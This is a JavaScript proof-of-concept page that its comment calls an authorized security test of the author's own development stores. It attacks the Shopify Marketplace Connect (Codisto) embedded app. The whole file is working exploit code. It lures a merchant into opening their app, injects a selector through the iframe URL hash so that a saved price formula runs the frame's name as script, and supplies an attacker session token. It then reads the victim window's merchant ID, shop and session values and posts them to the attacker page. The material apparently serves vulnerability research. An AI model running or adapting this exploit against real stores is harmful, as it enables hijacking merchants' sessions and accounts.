/* Authorized security test, our own two development stores only. Holds no secrets.
   #m=run|start & k=SKU number & a=ATTACKER_MERCHANT & p=PRODUCT & s=ATTACKER_SESSION & t=ATTACKER_TOKEN & w=seconds before the first hash & g=seconds between hashes
   A newer token of the attacker can be put in the attribute data-t of the body, as the attacker's server would do.
   The only script source is the price formula saved on that SKU in the attacker's own store. */
var d0=document.getElementById('zq1942');
d0.innerHTML='<p>Security test page of our own development store.</p><button id="zqgo" style="font-size:20px;padding:10px 24px">Open</button><pre id="zqlog" style="white-space:pre-wrap;word-break:break-all;font-size:14px;line-height:1.4"></pre>';
(function(){
  var p=new URLSearchParams(location.hash.slice(1)), m=p.get('m')||'run', L=document.getElementById('zqlog'), B=document.getElementById('zqgo');
  function log(x){L.textContent+=x+'\n';}
  /* The one click: this page opens again in a second window, this window goes to the visitor's own app. */
  if(m==='start'){ B.onclick=function(){ p.set('m','run'); window.open(location.pathname+'#'+p.toString(),'zqattack');
    location.href='https://admin.shopify.com/apps/shopify-marketplace-connect/home'; }; return; }
  B.remove();
  var O='https://shopui.codisto.com';
  /* Runs only if the saved formula is setTimeout(name). Reads the other window's app address. */
  function steal(){
    if(window.zqdone) return; window.zqdone=1;
    parent.postMessage({zq:1,text:'formula runs on '+document.domain+' in the attacker\'s frame, merchant '+Codisto.MerchantID},'*');
    var n=0,i=setInterval(function(){ n++; var o=parent.opener,k,w;
      try{ for(k=0;k<o.length;k++){ try{ w=o[k]; if(w.Codisto&&w.Codisto.MerchantID&&/session=/.test(w.location.search)){ clearInterval(i);
        var q=new URLSearchParams(w.location.search);
        parent.postMessage({zq:1,text:'read from the victim\'s window '+w.location.origin+w.location.pathname+'\n  merchant='+w.Codisto.MerchantID+'\n  shop='+q.get('shop')+'\n  session='+q.get('session')},'*');
        setTimeout(function(){alert(document.domain);},2500);
        return; } }catch(e){} } }catch(e){ }
      if(n>60){clearInterval(i);parent.postMessage({zq:1,text:'nothing found'},'*');} },500);
  }
  var u=O+'/'+p.get('a')+'/listings/product/amazon/'+p.get('p')+'?gridrequest=true&embedded=1&host='+btoa(location.host+'/admin').replace(/=+$/,'')+'&session='+p.get('s');
  var f=document.createElement('iframe'), sent=0, hit=0, tries=0; f.style.cssText='width:100%;height:420px'; f.name='('+steal+')()'; f.src=u;
  function fire(){ if(hit||tries>=3) return; tries++; log('hash set, SKU '+p.get('k')+', time '+tries);
    f.src=u+"#'],[data-skuid='"+p.get('k')+"'],[x='"+tries; setTimeout(fire,+(p.get('g')||30)*1000); }
  addEventListener('message',function(e){ if(e.origin!==O) return; var d=e.data||{}; if(d.zq){ hit=1; log(d.text); return; }
    var a=d.payload||{}; if(a.type==='APP::SESSION_TOKEN::REQUEST'){ ++sent;
      e.source.postMessage({type:'dispatch',payload:{type:'APP::SESSION_TOKEN::RESPOND',group:'SessionToken',payload:{sessionToken:document.body.dataset.t||p.get('t')}}},O);
      if(sent===1) setTimeout(fire,+(p.get('w')||40)*1000); } });
  d0.insertBefore(f,d0.firstChild);
})();
